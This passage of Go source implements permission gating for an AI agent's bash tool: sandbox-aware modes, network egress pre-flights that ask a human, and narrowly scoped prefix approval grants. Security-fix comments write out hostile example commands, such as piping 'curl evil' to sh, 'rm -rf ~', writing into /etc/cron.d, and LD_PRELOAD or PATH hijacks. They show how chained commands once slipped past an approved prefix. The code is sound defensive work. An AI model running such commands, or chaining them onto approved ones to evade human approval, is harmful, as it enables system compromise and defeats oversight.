		t.proxy.GrantRunHosts(token, sites)
		return token
	}
	once := newOnceEgressToken()
	hosts := append([]string(nil), sites...)
	if token != "" {
		hosts = append(hosts, t.approvalGrants.NetworkHostsFor(sessionID, agentID)...)
	}
	t.proxy.GrantRunHosts(once, hosts)
	return once
}

// networkNeed is the evaluate half of the D8 network pre-flight: the
// verdict over the classified text and whether a running allowance existed
// when it was read. networkPreflightFor and the P8 combined blind card
// (enforceBlindPreflight) both decide from it, so the timed-grant code below
// exists once.
type networkNeed struct {
	verdict  NetworkPreflightVerdict
	hasGrant bool
}

// evaluateNetworkNeed reads the agent's running network allowances and
// evaluates classify against them. It records and asks nothing.
func (t *ExecTool) evaluateNetworkNeed(classify, sessionID, agentID string) networkNeed {
	hasGrant := t.approvalGrants.HasNetworkGrant(sessionID, agentID)
	approvedHosts := t.approvalGrants.NetworkHostsFor(sessionID, agentID)
	return networkNeed{verdict: EvaluateNetworkPreflight(classify, hasGrant, approvedHosts), hasGrant: hasGrant}
}

// coveredNetwork is the posture of a need that does not escalate. Re-push
// (idempotent) rather than assume a prior call already registered this
// session's hosts with the proxy — cheap, and correct even if the proxy
// process were ever replaced mid-session. A command whose named addresses
// all hold a running allowance runs with the network posture those
// addresses were approved with.
func (t *ExecTool) coveredNetwork(need networkNeed, sessionID, agentID string) (bool, string) {
	widened := need.hasGrant || (need.verdict.Flagged && len(need.verdict.Hosts) > 0)
	return widened, t.grantEgressHosts(sessionID, agentID, need.verdict.Hosts, true)
}

// grantApprovedNetwork is the grant half of an APPROVED network escalation.
// "Approve once" (allowFor=0) widens THIS command's network posture without
// storing an allowance (single-use proxy token); "Allow for …" (C-26) stores
// the named addresses (or, none named, the usual ports to any address) for
// the agent until the chosen time ends via RecordNetworkGrantFor — in memory
// only, never written to the global config (D-13, founder decision B,
// point 2), and never the no-expiry RecordNetworkGrantWithHosts.
func (t *ExecTool) grantApprovedNetwork(sessionID, agentID string, hosts []string, allowFor time.Duration) (bool, string) {
	recordGrant := allowFor > 0
	if recordGrant {
		t.approvalGrants.RecordNetworkGrantFor(agentID, hosts, allowFor)
	}
	return true, t.grantEgressHosts(sessionID, agentID, hosts, recordGrant)
}

// networkPreflightFor is the D8 orchestration over classify (the command, or
// its segments that name no connected program); command is what the approval
// and audit show.
func (t *ExecTool) networkPreflightFor(ctx context.Context, classify, command, sessionID, agentID, toolCallID string) (granted bool, egressToken string, result *ToolResult) {
	need := t.evaluateNetworkNeed(classify, sessionID, agentID)
	verdict := need.verdict
	if !verdict.NeedsEscalation() {
		granted, egressToken = t.coveredNetwork(need, sessionID, agentID)
		return granted, egressToken, nil
	}
	t.emitPreflightEscalation(ctx, sessionID, agentID, command, audit.ShellPreflightNetwork,
		verdict.PolicyRule, networkEscalationNote(verdict.Hosts))
	approved, reason, allowFor := t.requestPreflightApproval(ctx, sessionID, agentID, toolCallID, command, "network_preflight",
		networkEscalationNote(verdict.Hosts), verdict.Hosts)
	// willRecordGrant reflects the person's actual choice (review finding
	// #5); RecordNetworkGrantFor itself emits exactly ONE FR-032(c)
	// shell.grant_recorded event for this one approval (D-13).
	t.emitApprovalDecision(ctx, sessionID, agentID, command, "network_preflight", approved, reason, allowFor > 0)
	if !approved {
		return false, "", shellDenialResult(ctx, reason, preflightDenialMessage("network", reason))
	}
	granted, egressToken = t.grantApprovedNetwork(sessionID, agentID, verdict.Hosts, allowFor)
	return granted, egressToken, nil
}

// enforceShellPermissionMode is ADR-092's entry point, called once per
// executeRun before guardCommand and turnKernelPolicy (shell.go): resolves
// the effective mode (D1), evaluates the D3 rule engine unconditionally
// (every mode — deny beats ask beats allow), and — Auto mode only, and only
// once resolveShellMode has confirmed a kernel sandbox is actually
// enforcing (FR-008) — runs the D7 filesystem and D8 network pre-flights.
//
// Returns (nil, non-nil ToolResult) on any hard refusal — the caller MUST
// return that result immediately and never spawn the command (FR-048: a
// denied escalation refuses outright, never runs un-widened).
func (t *ExecTool) enforceShellPermissionMode(ctx context.Context, command string) (*shellPermissionResult, *ToolResult) {
	// FR-032(c)/FR-046: wire this call's audit logger into the shared grant
	// store so RecordPathGrant/RecordNetworkGrant/RecordPrefixGrant/Record
	// (pkg/security/approvalgrants.go) can emit shell.grant_recorded at the
	// point the grant is actually persisted, colocated with the state
	// mutation rather than duplicated at every call site that might record
	// one. Idempotent and cheap (a mutex-guarded pointer set) — called once
	// per bash invocation, before any grant recording in THIS call could
	// occur.
	t.approvalGrants.SetAuditLogger(t.auditLogger)

	mode := t.resolveShellMode(ctx)
	sessionID := ToolTranscriptSessionID(ctx)
	agentID := ToolAgentID(ctx)
	toolCallID := ToolCallID(ctx)

	verdict := t.evaluateCommandRules(command)
	if verdict.Action == shellrule.ActionDeny {
		return nil, ErrorResult(shellRuleDenialMessage(verdict))
	}
	// Finding #11 (HIGH, 2026-09-23 security fix lane): a matching D3 ask
	// rule must produce a human prompt (or the finding #7 headless auto-
	// deny) in every mode except God Mode — not only Auto. Before this fix,
	// a bash tool policy resolved directly to "allow" (bypassing the D1
	// Ask/Auto/God mode selector entirely — a real, reachable operator
	// override, not merely a theoretical state) pinned mode to ShellModeAsk
	// here without the classic upstream ask-policy gate ever having run
	// (that gate only fires when the ceiling resolves to literally "ask"),
	// so an {action: ask, binary: npm, arg_prefix: publish} rule matching
	// `npm publish` produced NO prompt anywhere — mode != ShellModeAuto
	// skipped this branch, and toctouPolicy != "ask" meant
	// loop_run_turn_tools.go's own ask-policy branch never ran either.
	// FR-019 requires deny > ask > allow in every mode; this closes the gap
	// for the one mode (God) where an ask rule is correctly a no-op (no
	// approvals exist there at all — D1's own definition of God Mode).
	//
	// Gated on VerdictHasGenuineAskRuleMatch, NOT verdict.Action==ActionAsk
	// alone: evaluateSegment reports ActionAsk for a BLIND segment (an
	// unresolvable head — e.g. a `for i in $(seq 1 3)` loop's naive
	// "i" head-scan failing PATH resolution) with EXACTLY the same Action
	// value as a genuine operator rule match, even when zero command_rules
	// are configured at all. Widening this branch's mode reach (above)
	// without this distinction turned every blind segment — a routine,
	// benign occurrence any time a command uses a substitution or an
	// imperfectly-tokenized keyword — into a mandatory approval for every
	// unwired/default ExecTool (which resolves the nil-ShellMode fallback
	// to ShellModeAsk), breaking ordinary bash usage with zero rules
	// configured. A genuinely blind segment is a DIFFERENT, unrelated
	// concern (already handled by D7's own "blind spots route to ask"
	// posture inside enforceFSPreflight, and by the classic ask-policy gate
	// for real Ask-mode calls) — this branch exists only for an operator's
	// EXPLICIT {action: ask} rule.
	//
	// RuleAskSettled (§5.7): the agent loop's single upfront prompt already
	// carried this rule's context and a human approved it, so asking again
	// here would show a second dialog for the same call. A deny rule was
	// refused above regardless, and D7/D8 below still run.
	if mode != ShellModeGod && VerdictHasGenuineAskRuleMatch(verdict) && !RuleAskSettled(ctx) {
		approved, reason := t.requestRuleApproval(ctx, sessionID, agentID, toolCallID, command, verdict)
		if !approved {
			return nil, shellDenialResult(ctx, reason, fmt.Sprintf(
				"Command blocked: the ADR-092 D3 operator rule requires approval, and it was not approved (%s).", reason))
		}
	}

	result := &shellPermissionResult{mode: mode}
	if mode != ShellModeAuto {
		return result, nil
	}

	// Founder decision A (2026-09-24, "like Claude Code default"): with NO
	// kernel sandbox enforcing, Auto must not auto-run an arbitrary command
	// just because the tool-policy ceiling resolved to "allow". With a
	// kernel sandbox enforcing, this whole block is skipped — behaviour is
	// byte-for-byte unchanged (D7/D8 below run exactly as before).
	//
	// (a) A command entirely made of segments on the fixed read-only
	// allowlist (commandIsNoSandboxReadOnly) bypasses BOTH this gate AND
	// the D7/D8 pre-flights below outright: the allowlist's own membership
	// criterion (a binary with no flag that writes a path on its command
	// line — shell_path_guard.go's readOnlyShellCommands — plus git's
	// network-free read subcommands) makes both pre-flights structurally
	// inapplicable, so there is nothing left for them to check.
	//
	// (b) A command that defeats D7's tokenizer entirely (ClassifyPathOperations
	// returns ok=false — an unbalanced quote, a `$()`/backtick substitution)
	// is asked through THIS gate alone, once, rather than falling through to
	// D7/D8 below: D7's and D8's own blind-spot postures (fs_preflight_blind,
	// the network blind-need branch) both independently fail closed on the
	// exact same underlying parse failure (both classifiers are built on
	// tokenizeShellWords), so letting them run for real after this check
	// would ask twice for one unparseable command — violating "ask exactly
	// once" (founder decision A's invariant, proven by
	// TestEnforceShellPermissionMode_NoKernelSandbox_BlindCommandEscalates).
	// With a kernel sandbox enforcing this branch is never reached; D7/D8's
	// own independent (here, doubled) blind-spot asks are unchanged.
	//
	// (c) Otherwise, unless the command is fully covered by an operator D3
	// allow rule (verdict.FullyAllowed() — an allow rule does NOT bypass
	// D7/D8, matching TestAllowRule_DoesNotSuppressFSPreflightUnderAuto's
	// existing precedent) AND commandTriggersExistingPreflight reports that
	// D7 or D8 will ALSO need to ask (or refuse) on their own, this new
	// no_sandbox_ask gate is mutually exclusive with them (see that
	// function's own doc comment for why) — it fires only for the gap they
	// do not cover (a write via a relative path, or a command with no
	// filesystem/network signature at all), so a qualifying command asks
	// exactly once, never twice.
	if !sandbox.TurnPolicyBaseInstalled() {
		if commandIsNoSandboxReadOnlyFor(command, t.noSandboxSkillFolders(ctx)) {
			return result, nil
		}
		if _, ok := ClassifyPathOperations(command); !ok {
			approved, reason := t.requestNoSandboxApproval(ctx, sessionID, agentID, toolCallID, command)
			if !approved {
				return nil, shellDenialResult(ctx, reason, noSandboxDenialMessage(reason))
			}
			return result, nil
		}
		if !verdict.FullyAllowed() && !t.commandTriggersExistingPreflight(ctx, command, sessionID, agentID) {
			approved, reason := t.requestNoSandboxApproval(ctx, sessionID, agentID, toolCallID, command)
			if !approved {
				return nil, shellDenialResult(ctx, reason, noSandboxDenialMessage(reason))
			}
		}
	}

	// P8 §5 (Q3=A): an unreadable command asks ONE card for both blind
	// checks, as the last app-level gate.
	if _, ok := ClassifyPathOperations(command); !ok {
		return t.enforceBlindPreflight(ctx, command, result)
	}
	pathGrants, fsErr := t.enforceFSPreflight(ctx, command, sessionID, agentID, toolCallID)
	if fsErr != nil {
		return nil, fsErr
	}
	result.pathGrants = pathGrants

	networkGranted, egressToken, netErr := t.enforceNetworkPreflight(ctx, command, sessionID, agentID, toolCallID)
	if netErr != nil {
		return nil, netErr
	}
	result.networkGranted = networkGranted
	result.egressToken = egressToken
	return result, nil
}

// turnNetwork is this bash call's per-call network input to the kernel
// policy (ADR-092 D8/FR-042, corrected 2026-11-29 for #1044): the call's
// mode and D8 grant, and the port of the egress proxy this tool owns —
// read from the RUNNING proxy's listener address, never from gateway.port
// or the config, because the proxy listens on a kernel-chosen loopback
// port. The child's http_proxy/https_proxy point at exactly that port
// (sandbox.ResolveLimits → Limits.EgressProxyAddr), so without it a granted
// Auto call or an Ask call could not reach the proxy it is told to use.
//
// A proxy whose address does not parse to a non-zero port is an error, not
// "no proxy": silently rendering without it would recreate the unreachable
// proxy this exists to fix. The caller fails the call closed.
func (t *ExecTool) turnNetwork(perm *shellPermissionResult) (sandbox.TurnNetwork, error) {
	port, err := egressProxyListenerPort(t.proxy)
	if err != nil {
		return sandbox.TurnNetwork{}, err
	}
	auto := perm.mode == ShellModeAuto
	return sandbox.TurnNetwork{
		AutoDeny:        auto,
		Granted:         auto && perm.networkGranted,
		EgressProxyPort: port,
	}, nil
}

// egressProxyListenerPort returns the port of proxy's actual listener, or 0
// for a nil proxy (no proxy in force).
func egressProxyListenerPort(proxy *sandbox.EgressProxy) (uint16, error) {
	if proxy == nil {
		return 0, nil
	}
	_, portText, err := net.SplitHostPort(proxy.Addr())
	if err != nil {
		return 0, fmt.Errorf("egress proxy listener address %q: %w", proxy.Addr(), err)
	}
	port, err := strconv.ParseUint(portText, 10, 16)
	if err != nil {
		return 0, fmt.Errorf("egress proxy listener address %q: port: %w", proxy.Addr(), err)
	}
	if port == 0 {
		return 0, fmt.Errorf("egress proxy listener address %q has port 0, not a bound listener", proxy.Addr())
	}
	return uint16(port), nil
}

// bashPrefixMatchInputs resolves a bash tool call's args (as passed to
// Execute) into the (resolvedBinary, argWords, runInBackground) shape
// ApprovalGrantStore.IsPrefixAllowed needs — pkg/agent's
// CheckGrantOrRequestApproval extension (loop_policy.go) calls this so the
// classic "ask" tool-policy path (resolveAskPolicy) can ALSO consult a D4
// prefix grant, not only the exact-fingerprint one, without pkg/agent
// reimplementing D3's resolve-and-verify itself.
//
// ok is false when args carries no usable "command" string, the command is
// not a SINGLE segment (review finding #1 — see below), the segment is not
// "simple" (finding #1/#2), or the command's head cannot be confidently
// resolved without normalisation (finding #2) — the caller MUST treat that
// as "no prefix grant can apply," never as a match.
//
// # Review findings #1 and #2 (2026-09-23 security fix lane)
//
// Before this fix, this function resolved the head of the WHOLE raw command
// string via shellCommandHeadDetailed and then tokenised the WHOLE command
// for argument words — with no chain-operator splitting at all. A prefix
// grant recorded for "git status" therefore matched "git status && curl
// evil | sh" (the trailing words after "status" were never inspected
// beyond a simple ArgPrefix "starts-with" comparison, which by definition
// never notices what comes AFTER the matched prefix), "git status \nrm -rf
// ~" (same shape via a newline), and "git status > /etc/cron.d/x" (a
// redirection riding along as more "argument words"). It also discarded
// shellCommandHeadDetailed's third return (normalised), so "./git status"
// (a directory-stripped head) and "PATH=/tmp/evil git status"/
// "LD_PRELOAD=/tmp/evil.so git status" (a silently-skipped env-assignment
// prefix — the REAL, correctly-resolved git still runs, just under an
// attacker-controlled environment) all matched too.
//
// The fix: require EXACTLY one D3 segment (splitShellSegments — the same
// splitter D3's own EvaluateCommand uses, so the two can't drift, per the
// finding's own instruction), require shellrule.IsSimpleSegment on that one
// segment (closes the redirection/substitution/subshell/env-assignment
// shapes in one gate, shared with FullyAllowed's identical fix), and
// require an UN-normalised head (closes the look-alike/case-fold/directory-
// strip shape) before ever resolving or tokenising anything.
func bashPrefixMatchInputs(args map[string]any) (resolvedBinary string, argWords []string, runInBackground bool, ok bool) {
	command, _ := args["command"].(string)
	if command == "" {
		return "", nil, false, false
	}
	runInBackground = getBoolArg(args, "run_in_background")

	segments := splitShellSegments(command)
	if len(segments) != 1 {
		// A prefix grant is a single-segment concept — BashPrefixGrantFor
		// never derives one for a chained command (its own len(segments)!=1
		// check). The CHECK side must refuse the identical shape: without
		// this, a grant for "git status" would settle "git status && curl
		// evil | sh" because the old code only ever inspected the FIRST
		// segment's head, never noticed a second command chained after it.
		return "", nil, runInBackground, false
	}
	seg := segments[0]

	if !shellRuleSimpleSegment(seg) {
		// Redirection, command/process substitution, a subshell/grouping,
		// or a leading env-assignment prefix — none of these may ever be
		// silently settled by a prefix grant, even when a resolvable head
		// still sits at the front of the segment.
		return "", nil, runInBackground, false
	}

	head, fromExpansion, normalised := shellCommandHeadDetailed(seg)
	if fromExpansion || normalised || head == "" {
		// A normalised head (case-folded, directory-prefix stripped —
		// "./git", "GIT") must never satisfy a grant recorded against the
		// real, resolved binary; that is exactly the look-alike shape
		// FR-040 exists to refuse.
		return "", nil, runInBackground, false
	}
	path := os.Getenv("PATH")
	resolved, err := shellrule.ResolveBinary(head, path)
	if err != nil {
		return "", nil, runInBackground, false
	}
	words, tokOK := tokenizeShellWords(seg)
	if !tokOK {
		return "", nil, runInBackground, false
	}
	_, args2 := resolveShellHead(words)
	return resolved, args2, runInBackground, true
}

// shellRuleSimpleSegment applies shellrule.IsSimpleSegment using this
// package's own shellRuleOptions() platform selection, so the D4
// prefix-grant check and the D3 FullyAllowed fast path share one
// definition of "simple" (review finding #1's own instruction: "use the
// same segment splitter everywhere so the sites can't drift").
func shellRuleSimpleSegment(seg string) bool {
	return shellrule.IsSimpleSegment(seg, shellRuleOptions().Platform)
}

// BashPrefixGrantCheck is the seam CheckGrantOrRequestApproval's own
// bash-specific extension (pkg/agent/loop_policy.go) calls — kept here, and
// exported, so pkg/agent never needs its own copy of D3's resolve-and-verify
// logic. Returns false whenever grants is nil (the store's own
// nil-receiver safety already guarantees this, but the explicit check keeps
// this function's contract self-evident without relying on a reader already
// knowing that fact about *security.ApprovalGrantStore).
func BashPrefixGrantCheck(grants *security.ApprovalGrantStore, sessionID, agentID, toolName string, args map[string]any) bool {
	if grants == nil {
		return false
	}
	resolvedBinary, argWords, runInBackground, ok := bashPrefixMatchInputs(args)
	if !ok {
		return false
	}
	return grants.IsPrefixAllowed(sessionID, agentID, toolName, resolvedBinary, argWords, runInBackground)
}

// isPrefixGrantWrapperHead reports whether word is a wrapper head (ADR-092
// D4 FR-026) a prefix grant must never be offered for: a prefix derived from
// one of them is the wrapper alone (or "sh -c"), which would approve every
// later command run through that wrapper — so the approval is recorded as
// exact instead. Reuses shellrule.IsWrapperCommand — the R3 fix's single
// canonical wrapper list — rather than a second, independently maintained
// map; "sh" (in any letter case, shellrule.IsShHead) is checked separately
// because it is an INTERPRETER in R3's taxonomy (its own real command is
// invisible to the rule engine, handled by R3's interpreter fail-closed
// path), not a "command wrapper". It is excluded for every argument shape:
// SuggestedPrefix special-cases "sh -c" into a two-word prefix, and a
// script-file call such as "sh build.sh" would otherwise be offered a prefix
// that ignores which folder the script is read from.
func isPrefixGrantWrapperHead(word string) bool {
	return shellrule.IsWrapperCommand(word) || shellrule.IsShHead(word)
}

// BashPrefixGrantFor derives the D4 "prefix" scope grant for a bash call a
// human approved with scope=prefix, from the approval's own recorded args
// (never from client input). It uses the same resolution
// BashPrefixGrantCheck matches against (resolved head binary, argument
// words, run_in_background) and FR-026's suggested prefix for the argument
// part, so a recorded grant is exactly what the check side will find.
//
// ok is false — the caller records an exact grant instead, the safe
// direction — when no narrower-than-the-program prefix exists:
//   - the command has more than one segment (`a && b`, `a | b`): the
//     argument words of a single prefix would span into the next
//     segment's command;
//   - Windows (FR-041: exact-command grants only), an unresolvable head,
//     or a blind spot;
//   - the prefix is the bare program (`ls`) or a wrapper (`sudo …`,
//     `sh -c …`), which would approve every later use of it.
func BashPrefixGrantFor(args map[string]any) (security.ShellPrefixGrant, bool) {
	command, _ := args["command"].(string)
	if command == "" || len(splitShellSegments(command)) != 1 {
		return security.ShellPrefixGrant{}, false
	}
	resolved, _, runInBackground, ok := bashPrefixMatchInputs(args)
	if !ok {
		return security.ShellPrefixGrant{}, false
	}
	opts := shellRuleOptions()
	prefix, ok := shellrule.SuggestedPrefix(command, opts.Platform, opts.HeadResolver)
	if !ok {
		return security.ShellPrefixGrant{}, false
	}
	words := strings.Fields(prefix)
	if len(words) < 2 || isPrefixGrantWrapperHead(words[0]) {
		return security.ShellPrefixGrant{}, false
	}
	return security.ShellPrefixGrant{
		Binary:          resolved,
		ArgPrefix:       strings.Join(words[1:], " "),
		RunInBackground: runInBackground,
	}, true
}
